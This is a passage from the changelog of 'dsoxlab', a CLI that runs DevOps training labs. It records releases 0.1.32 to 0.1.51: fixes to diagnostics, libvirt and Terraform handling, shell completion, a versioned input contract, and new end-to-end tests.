  Terraform, for its part, exits on an entirely different message there
  (`storage pool 'x' is not active`), and the gesture that unblocks is
  `pool-start`. The two states are now told apart, each with its own
  remediation.

- **The remediation names the pool the repository really targets.** The "Pool
  Not Found" explanation printed after a failed `provision` hardcoded `default`.
  A catalog pointing at its own pool through `infra.providers.kvm.storage_pool`
  was handed the creation command for a pool nobody uses. The name is now read
  from the message libvirt produced.

### Added

- **`infra.providers.kvm.storage_pool` enters the documented contract.** The
  setting has been readable by the packaged template since 0.1.42 and described
  nowhere, so a trainer whose pool is not called `default` had no way to learn
  of it short of reading the packaged Terraform. `docs/contract-v1.md`, its
  French counterpart and `schemas/meta.schema.json` now carry it, with `default`
  as its default value. No contract version bump: an optional field with a
  default breaks no catalog.

- **A test reads the template and demands that the contract describe it.** It
  walks the `lookup(var.provider_config, …)` calls of the KVM `main.tf` and
  fails on any key that is steerable from `meta.yml` yet absent from the three
  documents, or whose default has drifted. The bidirectional check of
  `tests/test_json_schemas.py` cannot see these keys, since they never pass
  through `models/repo.py`: this is the door that was missing.

## [0.1.51] - 2026-08-21

### Added

- **A black-box end-to-end suite, `tests_e2e/`.** The 421 unit tests all speak
  to the engine from the inside. They prove the functions do what they say; they
  never prove that *the installed program* behaves as promised. A broken entry
  point, a data file missing from the wheel, a mis-declared `console_scripts`:
  none of it was detectable by a green suite. The new suite builds the wheel,
  installs it into a throwaway virtualenv and drives the `dsoxlab` binary by
  subprocess, asserting only on the exit code, stdout, stderr and the files left
  on disk.

- **The newcomer's path is replayed in full:** `demo`, `list-labs`, `run`,
  `check`, `scores`, from a bare machine to 100/100 on the packaged
  demonstration lab. It needs no KVM, no Incus, no Docker and no privilege — the
  demonstration catalog is a `shell` lab — and the job takes about six seconds,
  wheel build included.

- **The suite can fail, and that is the whole point.** The same lab is worth
  100/100 once solved and 0/100 with a non-zero exit code when it is not; taking
  its single hint drops the same flawless run to 80/100. Excluding the
  demonstration catalog from the wheel turns the packaging checks red and takes
  the whole journey down with them, which is the proof that what is under test
  is the distribution and not the source tree.

- **The "no `dsoxlab` import" rule is held by a test,** on the model of
  `tests/test_i18n_coverage.py`. Three doors, because one alone can be walked
  around: a syntax check over every file of the suite for `import dsoxlab`, a
  second for the dynamic route (`importlib.import_module("dsoxlab")`), and a
  third that reads `sys.modules` at run time, which no syntactic trick escapes.

### Changed

- **CI gains a job of its own, `End-to-end (black box, installed wheel)`.** It
  is kept separate from the unit matrix on purpose: a red end-to-end run and a
  red unit run do not mean the same thing, and only the first one says the
  packaged tool is broken. `tests_e2e/` carries its own `pytest.ini`, so
  `uv run pytest` still runs the unit suite alone and the contribution gate
  keeps its measured duration.

- The ruff step now lints `tests_e2e` as well, aligning it with the pre-commit
  hook, which has always run on every Python file of the tree.

## [0.1.50] - 2026-08-20

### Changed

- **Shell completion no longer relies on `shell_complete`, which typer
  deprecates.** The ten `lab_id` arguments (`show`, `run`, `course`,
  `challenge`, `guide`, `hint`, `check`, `submit`, `reset`, `clean`) went
  through click's `shell_complete=`, a keyword typer 0.27 warns about and
  announces the removal of. Moving to `autocompletion=` is not a rename: the
  callback no longer receives `(ctx, param, incomplete)` positionally, but the
  parameters typer derives from its annotations, and it now returns
  `(value, help)` pairs instead of click `CompletionItem` objects, which typer
  refuses. The help text next to each proposal, the lab title, is preserved:
  zsh still displays `lab-id -- Lab title`.

- **The suite no longer emits a single typer `DeprecationWarning`,** down from
  490 per run. A deprecation drowned in 490 others is no longer a signal, and
  the next one, the one that will matter, would have arrived in that noise.

### Added

- **Completion is now covered by tests that actually trigger it.** Nothing
  exercised the mechanism: the completion could have stopped proposing anything
  at all while ruff, mypy and the whole suite stayed green, and the failure
  would only have shown up as a `Tab` that does nothing on a learner's machine.
  The new tests ask the CLI for a completion the way the shell does, through the
  environment variable the generated zsh script sets, and read what comes back:
  the proposals themselves, the prefix filtering, the help text, all ten
  commands one by one, and the degraded cases (outside a lab repository, with a
  broken `meta.yml`, with a contract too recent to read) where the blind
  `except` must yield no proposal rather than a Python traceback in the shell.

## [0.1.49] - 2026-08-20

### Fixed

- **`doctor` declared Terraform green without reading its exit code.** The check
  ran `terraform version` and only ever looked at stdout: a binary that is
  present but unusable — corrupted plugin cache, broken wrapper, wrong
  architecture — exits non-zero with nothing on stdout, so the check printed
  "ok" and reported success. `provision` then failed on a machine `doctor` had
  just called ready, which is the worst thing a diagnostic can do. The exit code
  is now read, and the failure carries the last line of Terraform's own error.

- **A DHCP lease that libvirt refused was dropped in silence.** `provision`
  adds the missing static leases of an existing KVM network on a best-effort
  basis; a `virsh net-update` that failed logged nothing at all. Without that
  lease the host never gets its address, and the failure only surfaced much
  later as an "unreachable host" that named no cause. Best-effort now means
  "keep going", not "say nothing": the refusal is logged as a warning.

### Changed

- **The lint rule set is declared in full in `pyproject.toml`.** The
  configuration relied on ruff's default selection and only extended it with
  `S`. Ruff 0.16 widened that default: the same command, on the same code, went
  from 0 to 123 errors, none of which belonged to `E`, `F` or `S` — a change of
  scope nobody decided, arriving with a version bump. `select` now replaces the
  default rather than extending it (`F`, `E`, `W`, `I`, `UP`, `B`, `S`, `SIM`,
  `ISC`, `RUF`, `PLE`, `PLW`, `BLE`, `DTZ`, `LOG`, `G`, `PTH`, `PYI`, `EXE`,
  `FURB`), and every family left out is named there with the measurement that
  justifies it.

- **Every `subprocess.run` now states whether it checks its exit code.** The 19
  calls that omitted `check=` were reviewed one by one: all 19 were deliberate —
  a probe whose exit code *is* the answer, a wait loop, a fix cascade that must
  survive one failure. They now say so with `check=False` and a comment. One of
  them, however, read its exit code nowhere, and that one was the Terraform bug
  above.

- **`typer` 0.26.8 → 0.27.1, `pre-commit` 4.6.0 → 4.6.2, `ruff` → 0.16.3.**

## [0.1.48] - 2026-08-20

### Fixed

- **`virsh` was called through `sudo` without need, which switched the
  diagnosis off exactly where it helps most.** The configuration libvirt
  recommends is to add the user to the `libvirt` group: they then reach the
  system URI without `sudo`, and with no `NOPASSWD` anywhere. Requiring
  `sudo -n` up front therefore answered "hypervisor cannot be queried" on a
  machine where `virsh list --all` works perfectly, and that machine is the one
  belonging to a learner discovering the tool. dsoxlab now detects the path that
  answers, direct first then `sudo -n`, and declares the URI
  (`--connect qemu:///system`) instead of depending on whichever one the
  distribution picks: the real reason `sudo` was needed here was the URI, not
  the privilege.

  The `-n` is kept on the fallback, and it is not decorative: the output of
  these commands is captured, so a password prompt would have no terminal to
  appear on and the call would hang until the timeout.

  The snapshot backend now goes through the same door. Its four calls hardcoded
  `sudo virsh` **without** `-n`: those were the ones that would hang.

- **`status` printed two markers per host line**, `✘   ✘ host.lab`, because
  `error()` already emits one. It reads as a rendering bug in the very output we
  show a learner.


- **A failed `provision` left machines behind, and `destroy` reported success
  without seeing them.** When `libvirt_domain` fails at startup, the provider
  has already *defined* the domain but never records it in the Terraform state.
  `terraform destroy` therefore had nothing to delete: the command printed
  `✔ Infrastructure destroyed.` and exited 0 while the machines were still
  standing, and every later `apply` died on `domain already exists`. On a fresh
  Ubuntu, where the first provisioning fails for other reasons, no `dsoxlab`
  command got the learner out — and the recovery procedure documented in the
  catalogues is precisely `destroy` then `provision`.

  `provision` now looks at the hypervisor before starting: machines declared in
  the `meta.yml` that exist there without being in the state are named, along
  with the exact `virsh undefine` command that removes them, and the command
  exits 5 instead of spending a minute on an `apply` that cannot succeed.
  `destroy` looks again once Terraform has finished, and removes what it left
  behind — after an explicit confirmation, since nothing proves to `dsoxlab`
  that a domain with the same name is its own. `--yes` counts as confirmation.
  A refused confirmation, or a removal that fails, exits 6 and names the manual
  command: a machine still standing must never be reported as destroyed.

  Only the `infra.hosts[].name` entries of the current repository are ever
  considered, so a machine this catalogue does not declare is never named and
  never removed. A successful `provision` followed by a `destroy` behaves
  exactly as before, with no extra warning. (#107)

- **`status` never asked libvirt for its state: two guesses instead of a
  diagnosis.** The command captured the real reason for each SSH failure, host
  by host, then discarded it to print a sentence offering two causes at once
  (`Cloud-init may still be running … or run 'dsoxlab provision'`). Both were
  wrong in the observed case: three hosts, one answering, two on
  `No route to host`. `EHOSTUNREACH` and `ECONNREFUSED` say **opposite** things
  about a machine, and the tool treated them alike.

  On a provider whose machine state can be queried, `status` now asks the
  hypervisor and names one cause, and one gesture, per host: a domain that does
  not exist points at `dsoxlab provision`; a domain that is stopped points at
  `virsh start` and says which state libvirt reports; a running domain with no
  DHCP lease points at `virsh console`; a running domain holding its address
  points at cloud-init and at waiting. Where the hypervisor cannot be asked, the
  SSH layer alone still separates "nothing answers at this address" from
  "something answers and refuses the port".

  The interrogation is lazy — nothing is asked while every host answers — and
  never fatal. A provider with no queryable state, a missing `virsh`, a refused
  `sudo` or a dead daemon all fall back to the previous behaviour **and say so**,
  because turning "I could not look" into "nothing exists" would be a false
  diagnosis. `--json` carries `domain`, `domain_state` and `cause` per host, plus
  a `hypervisor` block that distinguishes an empty answer from no answer at all.
  (#122)

### Changed

- **`virsh` is invoked as `sudo -n virsh`.** The output of these commands is
  captured, so a password prompt had no terminal to appear on and the call hung
  until the timeout. With `-n`, `sudo` refuses immediately and the caller can
  report it. This also affects the KVM snapshot backend, which used the
  interactive form.

- **`status` runs its SSH probes under `LC_ALL=C`.** The failure reason comes
  from `strerror`, which the C library translates: without this lock,
  `No route to host` reads differently on every machine and no diagnosis could
  recognise it.

- `incus` and `outscale` are explicitly out of scope for hypervisor
  interrogation, and the code says why: the incus template creates
  `incus_instance` resources, which the incus daemon owns and `virsh` cannot
  see, and Outscale is a remote cloud with no local hypervisor. Both keep their
  previous behaviour, stated rather than silent.

## [0.1.47] - 2026-08-20

### Fixed

- **KVM snapshots aimed at a domain that does not exist.** The packaged
  Terraform template names each libvirt domain after `infra.hosts[].name` from
  `meta.yml`, unchanged, so a FQDN: `control-node.lab`. The snapshot backend
  assumed the opposite convention and cut the FQDN at the first dot, so
  `create`, `revert`, `delete` and `list_` all targeted `control-node`, which
  libvirt does not know. Verified on a real hypervisor: `virsh domstate
  control-node` answers `failed to get domain`, `virsh domstate
  control-node.lab` answers `running`.

  The domain name is now **resolved against libvirt** instead of being rebuilt
  from a convention: the FQDN first, which is what the template produces, then
  the short name as a fallback for infrastructures created by an earlier
  version of the template. Renaming domains on the Terraform side would have
  recreated every VM of every catalog for no benefit.

  A host that matches no domain now raises an error naming the host, the names
  tried and the domains that do exist, instead of letting `virsh`'s laconic
  `error: failed to get domain` surface. `delete` stays best-effort and only
  logs, so that cleaning up what is already gone never fails.

  Nothing activated this path — no lab in any catalog sets
  `snapshot_required: true`, and the module had no test — which is how the two
  conventions drifted apart in silence. The module docstring, which stated the
  wrong convention and authorised the drift, is corrected, and the resolution
  is now covered by tests.
## [0.1.46] - 2026-08-20

### Added

- **The input contract is versioned: `schema_version` in `meta.yml` and
  `lab.yaml`.** These two files are the public interface of the engine, and
  until now that interface had no number. A field changing meaning could
  therefore be neither announced, nor detected, nor refused: it showed up as a
  lab disappearing from the catalog, without a word. That is the most expensive
  symptom to diagnose in the whole project.

  Leaving the field out means **version 1**, so none of the 284 labs of the
  three existing catalogs has anything to change: not one declares it today.
  A file that declares a version this dsoxlab does not read is now named, and
  named differently depending on which file it is. A `meta.yml` from the future
  **stops the command**, because it describes the whole catalog and reading it
  wrong would make everything downstream untrustworthy. A single `lab.yaml` from
  the future is **left out with a warning** while the rest of the catalog is
  served normally, because otherwise nobody could ever publish the first v2 lab
  without breaking every learner not yet upgraded.

  The read is strict where the rest of the contract is lenient: `"1"`, `1.0` and
  `true` are refused rather than rounded. A version number is not a measurement,
  and silently turning `1.5` into `1` is exactly the silence this field exists to
  remove.

  Not to be confused with the JSON output version (`reporting/machine.py:
  SCHEMA`), which versions what dsoxlab **writes** for other programs. Two
  contracts, two audiences, two rhythms. They are never bumped together.

- **`dsoxlab validate-structure` now sees files that no other check can see.**
  It reads `schema_version` straight from disk, before discovery. Every other
  validator iterates over labs that were already loaded, so a file the parser
  rejects has always slipped through validation without a word. This one reports
  it, names the file, and gives the value.

- **`schemas/lab.schema.json` and `schemas/meta.schema.json`, published for
  editors and CI.** Put a `# yaml-language-server: $schema=…` line at the top of
  a file and any editor running `yaml-language-server` completes the fields and
  underlines mistakes as you type. A catalog repository can also validate its own
  YAML in CI without installing the Python tool.

  A schema that lies is worse than no schema, because it carries authority it
  does not deserve. So a test confronts both schemas with the parser **in both
  directions**: it reads `models/lab.py` and `models/repo.py`, extracts the keys
  they actually look up, and demands equality with the schema's `properties`. A
  field read by the code and missing from the schema fails; a field invented in
  the schema and read nowhere fails too; and a new nested mapping in the parser
  fails until it is described. The enumerated values are checked against the code
  constants rather than copied.

- **The v1 contract is written down**: [`docs/contract-v1.md`](docs/contract-v1.md)
  and its French counterpart list every field, whether it is required, the
  enumerated values, what may be added without a version bump, what would demand
  a v2, and the migration path to that v2 with the command that will help.

### Changed

- `discovery/scanner.py` gained `scan_catalog()`, which returns the labs **and**
  the files it had to leave out. `discover_labs()` keeps its signature and
  behaviour, as a wrapper. Callers that want to tell the user what is missing now
  can; the others are untouched.

## [0.1.45] - 2026-08-19

### Added

- **`dsoxlab demo`: a first lab you can play right after installing, with
  nothing to clone and nothing to provision.** Between `uv tool install dsoxlab`
  and the first lab played, there was an implicit piece of knowledge: that labs
  live in other repositories, which ones, and that you have to stand inside one.
  Whoever installed the tool and ran it where they were got nothing, with a `0`
  exit code saying all was well.

  The demonstration catalog holds a single `shell` lab, and **its subject is
  dsoxlab itself**: the run / course / challenge / hint / check loop, nothing
  else. That is what keeps it clear of the anti-pattern this project forbids,
  which is shipping lab templates for a technical domain. Playing it takes about
  five minutes and ends on 100/100, a path an end-to-end test walks in full.

  An existing installation is never overwritten: that directory holds the
  learner's progress and answers, and `--force` is required to start over.

- **Documentation can no longer lie about the CLI.** A new test closes both
  directions: every command quoted in the docs exists, and every command of the
  CLI is described in `fullhelp`, in English and French alike. It immediately
  found that `provision`, `destroy`, `ssh` and `status` were described **nowhere**
  in the guide, though they are the four infrastructure commands. They are now.

- **The README now opens on the user's installation, not the contributor's.**
  It started with `git clone` and `uv tool install --editable .`, a development
  setup, while the package is published on PyPI and `doctor` already recommended
  the PyPI install. A reader following it ended up with an editable checkout they
  had no reason to want. The path is now: install, play a lab, then pick a
  catalog.

- **The command table is generated from the CLI** (`scripts/generer-doc.py`),
  between markers, in both languages. Written by hand it had drifted without a
  sound: it still described `dsoxlab clean` running a `cleanup.sh`, which the
  zero-bash rule forbids, and it was missing `demo` and `support`. A pre-commit
  hook and a test refuse a stale version.

### Fixed

- **The Persistence section was wrong on all three counts.** It announced
  `~/.local/share/dsoxlab/progress.db`, a `~/.config/dsoxlab/config.yaml` and an
  `XDG_CONFIG_HOME` override. Checked against the code: the database is
  `<catalog>/.dsoxlab.db`, no configuration file is read anywhere, and the
  variables actually honoured are `XDG_DATA_HOME`, `XDG_STATE_HOME` and
  `XDG_CACHE_HOME`. Progress is **per catalog**, which the section now says.

- **`fullhelp` was missing five commands**, four of them long-standing:
  `provision`, `status`, `ssh`, `destroy`, and the new `demo`. A command absent
  from the guide does not exist for whoever reads it.

## [0.1.44] - 2026-08-19

### Added

- **`dsoxlab support`: a diagnostic report ready to paste into an issue.**
  Answering "it does not work" meant asking back for the version, the system,
  the provider, the catalog, the state of every dependency. Each round trip
  costs a day, and the tool already knew all of it. The command gathers it in
  one Markdown block, with `--json` for the same content as a machine document.

  **Anonymised by default, and tested as such**, because this report is meant to
  be pasted publicly: the home directory becomes `~`, the user name becomes
  `<user>`, public IPv4 addresses become `<ip>`, and the machine name is simply
  never collected. Private addresses stay readable on purpose: `10.10.30.11` is
  a lab VM, it identifies nobody outside the local network, and hiding it would
  make every infrastructure report useless.

  The bug report template and both `CONTRIBUTING` files now ask for this report
  instead of three fields to copy by hand.

- **`--verbose` / `-v`, `--debug`, and a persistent log.** Eleven engine modules
  write to a logger, and none of those messages ever reached a user or a file.
  The costliest case is known: a `lab.yaml` that raises while parsing is
  swallowed by a `logger.warning` then a `continue`, so the lab vanishes from
  the catalog **without a word**. That is the first symptom a catalog author
  meets, and the hardest to diagnose.

  Warnings are now shown by default, because a vanished lab is a real loss of
  content that both the author and the learner need to see. `-v` adds the
  informational level, `-vv` (or `--debug`) the full detail, and `DSOXLAB_LOG`
  does the same for cases where the command line is out of reach.

  Diagnostics always go to **standard error**, never to standard output: `--json`
  stays machine-readable even in verbose mode, which a test pins down.

  A rotating log is written to `~/.local/state/dsoxlab/dsoxlab.log` regardless of
  any option, bounded to 1 MB and three archives. That is what makes it possible
  to attach a trace to a bug report *after the fact*, instead of asking the user
  to reproduce with the right flag. A log that cannot be written (read-only HOME,
  full disk) never fails the command: it is a convenience, not a dependency.

## [0.1.43] - 2026-08-19

Three defects that only ever showed up on a user's machine: a completion that
did not complete, a launcher that did not launch, and a CLI that refused to
start because of its own state file.

### Fixed

- **Shell completion asked the CLI through a variable it does not listen to.**
  The generated script used `_DSOXL_COMPLETE`, while Click derives
  `_DSOXLAB_COMPLETE` from the program name. dsoxlab therefore answered with
  its help page, which the shell then tried to evaluate on every Tab. The zsh
  file was misnamed too (`_dsoxl` instead of `_dsoxlab`), so zsh never loaded
  it whatever it contained. The variable is now derived from the program name
  rather than copied, so the two cannot drift apart again.

- **The generated wrapper broke on any path containing a space.** It wrote
  `exec /home/me/My Tools/dsoxlab "$@"` unquoted, which the shell split into
  two arguments and reported as "not found". The path is now quoted with
  `shlex.quote`.

- **`dsoxlab install` no longer overwrites the launcher of `uv tool` or
  `pipx`.** It writes to exactly the path those tools use. The damage was worse
  than a plain overwrite, and it took a mutation test to see it: writing to a
  symlink writes to its *target*, so dsoxlab replaced uv's real binary with a
  script that `exec`s itself. The symlink survived, `resolve()` did not move,
  and the command looped forever. When a launcher already leads to this binary,
  it is now left alone.

- **A malformed `.dsoxlab-context.json` no longer takes the whole CLI down.**
  The `except` covered `JSONDecodeError` and `OSError` only, while `null`
  raised `TypeError`, `"foo"` raised `ValueError`, a non-object root raised
  `AttributeError`, and a file of arbitrary bytes raised `UnicodeDecodeError`,
  which descends from `ValueError` rather than `OSError`. Thirteen malformed
  shapes are now absorbed into an empty context, with a warning naming the
  file. Losing the context costs a `dsoxlab use`; raising cost every command,
  including those with nothing to do with it.

## [0.1.42] - 2026-08-19

An audit run on a fresh Ubuntu 24.04 VM measured **six undocumented steps**
between a green `dsoxlab doctor` and the first playable vm lab. A beginner
stops at the first one. This release closes that gap: the diagnostic now names
what is missing, before the failure rather than after it.

### Fixed

- **`ansible-core` is now a declared dependency, so a vm lab can actually
  run.** `ansible-runner` does not pull it in, contrary to what this project's
  own comment claimed: the installed tool weighed 18 MB and its `bin/`
  contained neither `ansible` nor `ansible-playbook`. Every `dsoxlab run` on a
  vm lab exited with `rc=127`, the shell code for "command not found", which
  nothing translated. The check made it worse by testing only that the
  `ansible_runner` module imports: it reported OK on a machine where no
  playbook could run. It now tests both halves, and the error message names
  `ansible-core` rather than sending the user to reinstall what they already
  have.

- **`instructor bootstrap` no longer exits 0 after printing a blocking
  error.** It reported `✘ terraform not found in PATH` and returned success. A
  learner checking the exit code, or an install script, concluded all was well
  while the SSH key had just been created for infrastructure nothing could
  provision.

- **The Terraform error no longer points at a command that does not install
  it.** `provision` said "run: dsoxlab instructor bootstrap", which only
  reports the absence in turn. The loop was closed. It now gives the install
  URL.

- **`doctor` no longer writes "not required here" above a component that is
  required.** On a catalog with 64 vm labs out of 84 and no provider selected
  yet, both hypervisors were listed under "Informational — not required here",
  followed by "these components block nothing in this repo". The checks
  deliberately stay out of the required table, since `--fix` would otherwise
  offer to install kvm **and** incus for a choice not yet made; it is the
  heading that had to tell the truth.

### Added

- **`doctor` checks Terraform, `ansible-playbook`, the libvirt pool and the ISO
  tool.** Terraform was verified nowhere, though `provision` cannot run without
  it. The libvirt `default` pool does not exist on a fresh install, and
  provisioning failed on a raw "Pool Not Found". Incus builds its
  `agent:config` CD-ROM on the host, so without `genisoimage` no instance
  starts at all. Each of these only appears when it applies: a shell-only
  catalog sees none of them, and the configuration checks stay silent while the
  hypervisor itself is missing, so one cause does not produce three red lines.

- **The libvirt storage pool is configurable** through
  `meta.yml: infra.providers.kvm.storage_pool`. The name was hardcoded in four
  places of the KVM template, so a repository could not target its own pool.

- **Known provisioning failures now come with their cause and their fix.**
  Terraform is exact but opaque to a newcomer. Three messages have a known
  cause and a one-line remedy: AppArmor denying VM disks, the missing storage
  pool, and a domain left behind by an earlier failed run. Note that the
  AppArmor case is only ever raised **after** the failure, never as a
  prediction: measured on a machine where AppArmor is enabled, the override
  absent, and eight libvirt domains running without incident, so its absence
  proves nothing on its own.

## [0.1.41] - 2026-08-19

### Added

- **`DSOXLAB_HOST_READY_TIMEOUT` sets how long `provision` waits for a host to
  become reachable.** The delay was hard-coded to 180 s. On a modest machine,
  booting several VMs at once saturates the CPU: a usage report measured a host
  ready at 181 s, one second after the wait had given up, while an audit on
  8 vCPU measured the same hosts ready in 45 s. The CPU at parallel boot is the
  limiting factor, and the learner's hardware is a property of their machine
  rather than of the labs repository, so this is an environment variable and
  not a `meta.yml` key. A value that is not a positive number falls back to the
  default instead of failing the provision, and the timeout message now names
  the variable.

- **AlmaLinux VMs install the Incus agent from the `agent:config` CD-ROM when
  the image has not done it itself.** The RHEL family ships no 9p driver
  (measured: no `9p` entry in `/proc/filesystems`), which is how cloud images
  normally fetch that agent. Without an agent Incus reports no IP at all, and
  the readiness wait expires on a VM that booted perfectly.

  This is a safety net, not the fix of a reproduced defect: on Incus 6.0.0 with
  `images:almalinux/10/cloud`, the agent already arrives through that very
  CD-ROM and provisioning succeeds without this block. It covers the setups
  where it does not, which is what a user reported in real use.

  The block is a no-op everywhere else, and it discriminates on the presence of
  `install.sh` rather than on `/dev/sr0`, because the KVM provider attaches a
  CD-ROM too (its NoCloud seed). It can never exit non-zero either: a failing
  `runcmd` ends cloud-init in `status: error`, which on its own is enough to
  hang that same wait.

## [0.1.40] - 2026-08-13

### Fixed

- **A running container is reused only if it matches the declaration.** Reuse
  was decided on the container name alone. Two labs of the same repository
  declaring a service under the same `name` but with different `ports`, `env`,
  `image` or `run_args` therefore shared whichever container came first: the
  second lab started against a service that had neither its ports nor its
  launch arguments, failed where the learner had done nothing wrong, and nothing
  reported why. The declared configuration is now stamped on the container as a
  label at `docker run` and compared on reuse; a divergent container is
  replaced. A container left by an earlier version carries no label, so it is
  treated as divergent and recreated once.

## [0.1.39] - 2026-07-28

### Added

- **Services of a repository share a Docker network, and reach each other by
  name.** A lab often needs more than one container — an application and its
  database. On Docker's default bridge there is no name resolution: the
  application can only reach the database through an IP nobody knows in advance,
  so such a lab could not be declared at all. Each service now joins a
  *user-defined* network `dsoxlab-<repo_id>` with its declared `name` as alias,
  which is what makes `DATASOURCES_DEFAULT_HOST: db` writable in a `lab.yaml`.
  The network is created on demand and survives a concurrent creation.

## [0.1.38] - 2026-07-28

### Added

- **`runtime.services[].post_start`: a service can be initialised, not just
  started.** A container that boots is rarely a usable service — a database
  wants its schema, a vault its secrets, a registry its repository. Until now
  that step fell back to a bash script at the lab root, which the learner had to
  remember to run: labs that skipped when the service was missing, or failed
  when it was there but empty. The declared commands run inside the container
  once it is ready, through `docker exec` with **no shell** (no expansion, no
  pipe, no redirection). Each entry may be written as a readable string
  (`vault kv put secret/lab k=v`, split the way a shell would, quotes honoured)
  or as an explicit argv (`["vault", "kv", "put", …]`).

  They are **replayed on every start**, including on a container that was
  already up: that is what makes the starting state identical from one lab to
  the next, whatever the previous exercise left behind — so they must be
  idempotent, exactly like a `setup.yaml`. A failing command raises
  `ServiceError` and stops the lab, naming the offending command and the
  service output, rather than letting the tests record a silent zero.

  dsoxlab stays domain-agnostic: it runs what the lab declares and knows nothing
  of secrets or schemas.

- **`runtime.services[].ready_exec`: the only trustworthy readiness signal.**
  `ready_tcp` alone is a **false positive whenever the port is published**:
  Docker installs its proxy on the host port at `run` time, and that proxy
  accepts connections before the service listens. Measured, not assumed — a
  connection succeeds on a `-p 8299:1234` whose container listens nowhere. The
  probe declared here runs *inside* the container (`vault status`,
  `pg_isready`, `redis-cli ping`…) and is retried until it succeeds or
  `ready_timeout` expires. It must be side-effect free; initialisation belongs
  in `post_start`, which now waits for the probe.

### Fixed

- **`ready_tcp` documented as what it is: a HOST port.** The docstring said
  "in the container, host side", which reads either way. It matters as soon as
  a lab remaps to cohabit: with `ports: ["8201:8200"]`, a `ready_tcp: 8200`
  probes the host's 8200 — somebody else's service — and declares it ready.

## [0.1.37] - 2026-07-28

### Fixed

- **A `shell` lab can finally ship a local module.** `ShellRuntime` copied every
  fixture on its **base name**, so `modules/stockage/main.tf` landed on
  `main.tf` and **silently overwrote** the root `main.tf`. Any lab teaching
  Terraform modules was therefore impossible to build, and the failure was
  invisible: the workdir looked plausible, only its content was wrong. The
  module docstring already promised `<lab>/fixtures/<file>` →
  `<lab>/<workdir>/<file>` with nested examples, so the code contradicted its
  own contract. The declared path is now **preserved** and intermediate
  directories are created. A path that is absolute or contains `..` is refused
  with a warning instead of being followed, so a fixture never writes outside
  the workdir. Strictly additive: none of the **136** fixtures declared across
  the three lab repositories uses a `/`, so no existing lab changes behaviour.

## [0.1.36] - 2026-07-27

### Added

- **Containerised services a lab needs, started automatically.** Some `shell`
  labs target an API the workstation does not host (a cloud emulator, a
  database, a registry). Instead of a manual `docker run` in every scenario, a
  lab now declares its service in `runtime.services`, and dsoxlab starts the
  container before `run`/`check` and stops it at `clean`. The engine stays
  **domain-agnostic**: it launches the **image the lab declares**, on the ports
  the lab declares, and knows nothing about the emulated product. Each container
  is namespaced `dsoxlab-<repo_id>-<service>`, and `ready_tcp` waits for the port
  to accept a connection before proceeding. Docker is the engine; if it is
  unreachable, `run`/`check` fail with a clear message rather than a Docker
  traceback. Verified live against the repository's cloud emulator: the service
  comes up on its port and is removed on `clean`.

Both fixes come from running a full validation campaign over an 84-lab
catalog: one incident, one leak that the campaign made visible.

### Fixed

- **`instructor bootstrap` could write an SSH key outside any lab repository.**
  It created `<root>/ssh/id_ed25519` from whatever `get_lab_home()` returned,
  and that function falls back to the **current directory** when it finds no
  `meta.yml`. Run from the tool's own repository, the command therefore dropped
  a passphrase-less private key into a public repo, where no `.gitignore`
  covered it. The `detect-private-key` hook would have refused the commit
  (verified: it exits 1 with "Private key found"), so nothing leaked, but a
  hook is bypassable with `--no-verify` and a lab key has no business being
  there. The command now refuses when the target has no `meta.yml`, and names
  the fix (`--lab-home`). Defence in depth: `ssh/`, `*.pem`, `id_ed25519` and
  `id_rsa` are now gitignored here.
- **A file descriptor leaked on every playbook run.** `_read_stdout()` read
  `ansible-runner`'s artifact file and never closed it. Harmless on one lab,
  measurable across a campaign that chains 84. The `ResourceWarning` that
  reported it was drowned in the library's own `DeprecationWarning` noise:
  once that noise was filtered, a `vm` lab went from 26 warnings to zero.

## [0.1.34] - 2026-07-27

### Fixed

- **21 user-facing strings ignored `DSOXLAB_LANG`.** The i18n rule ("every
  displayed text goes through `_()`") was stated in prose only, and prose does
  not hold: option helps and messages had drifted back into literals. Some were
  French, so an English run printed French (`dsoxlab use --provider`,
  `provision --host` and `destroy --host` helps, `Host inconnu`,
  `Cible Terraform`, the whole `doctor --fix` sudo pre-flight); others were
  English, so a French run printed English (every progress-bar label: Ansible
  task names, `Terraform init complete`, `Nothing to do`, test progress). All
  of them now live in the EN and FR catalogs, which reach 315 paired keys.
- **`destroy --host` lost its sharpest warning** while being extracted, and it
  is restored: Terraform destroys everything depending on the target, so the
  option does **not** isolate one VM from the others.

### Added

- **A guard that keeps the rule true** (`tests/test_i18n_coverage.py`): it
  parses `cli.py` and rejects any `help=`/`description=` that is not an `_()`
  call, and any literal sentence handed to `error/info/warn/success`. Pure
  layout around translated values (`f"  ✔ {fqdn} ({ip})"`) still passes. The
  guard was run against the previous commit, where it reports all 21
  violations, so it is known to fail when it should.

## [0.1.33] - 2026-07-27

Both changes come from a learner's report on their first session with the
tool: the first command they ran showed three failures, and the first
course they read scrolled off the screen.

### Fixed

- **`doctor` reported `pytest` as missing while `check` ran it fine.** The
  diagnostic looked for a `pytest` binary in `PATH`, whereas `check` resolves
  it through `resolve_pytest_cmd()`, which starts with `sys.executable -m
  pytest` — the tool's own environment, where pytest and pytest-testinfra are
  declared dependencies. So the table said red on a component that worked,
  and the remediation it offered (`uv add --dev pytest pytest-testinfra`)
  had the learner install what they already had. Both paths now share the
  same resolution, and an unresolvable pytest points at reinstalling the
  tool.

### Changed

- **`doctor` now separates what blocks this repo from what merely informs.**
  A repo whose labs are all `shell` needs no hypervisor at all; a repo that
  has picked `kvm` does not need incus. Those checks moved to an
  *Informational* table that never shows red and that `--fix` leaves alone,
  with a line saying why they are not required here. On a catalog like
  `terraform-training` (no `infra:` block, every lab `shell`), the diagnostic
  is now entirely green.
- **An unresolved provider is reported as a decision, not a failure.** When
  the `meta.yml` declares several candidates and none is active, the check is
  blocking — `provision` cannot run — but carries a *to be chosen* status and
  names the command to run. It stays a hint, never an auto-applied fix:
  picking a provider silently would decide how the learner's labs run.
- **`--fix` states its limits.** It only ever touched the components it has a
  command for; now the output says so, and points at manual remediation when
  nothing can be automated.

### Added

- **Long output goes through the pager.** `course` prints a whole README when
  the lab declares no `course.yaml` — up to a thousand lines in existing
  catalogs — which a plain local terminal cannot scroll back through. `course`
  and `challenge` now page their output when it is taller than the screen.
  Never in a pipe or a redirection, so scripted output stays plain text, and
  never for output that already fits. `$DSOXLAB_PAGER` (then `$PAGER`)
  chooses the pager, defaulting to `less -R`; `--no-pager` restores the raw
  dump.

## [0.1.32] - 2026-07-23

### Added

- **Debian 12 (bookworm) support across the three providers.** The `debian12`
  distro was already mapped to an image (qcow2 URL for kvm, `images:debian/12/cloud`
  alias for incus) and to a `debian` cloud-init template, but that template did
